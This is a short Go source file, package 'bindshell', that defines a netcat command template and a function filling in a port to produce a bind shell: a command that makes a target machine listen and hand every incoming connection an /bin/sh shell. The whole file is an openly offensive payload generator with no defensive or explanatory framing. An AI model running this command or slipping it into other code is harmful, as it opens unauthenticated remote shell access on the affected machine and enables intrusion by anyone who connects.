package bindshell

import "fmt"

const NetcatDefault = "nc -l -p %d -e /bin/sh"

// Gaping returns a command that makes the target listen on port and hand each connection a shell.
func Gaping(port int) string {
	return fmt.Sprintf(NetcatDefault, port)
}
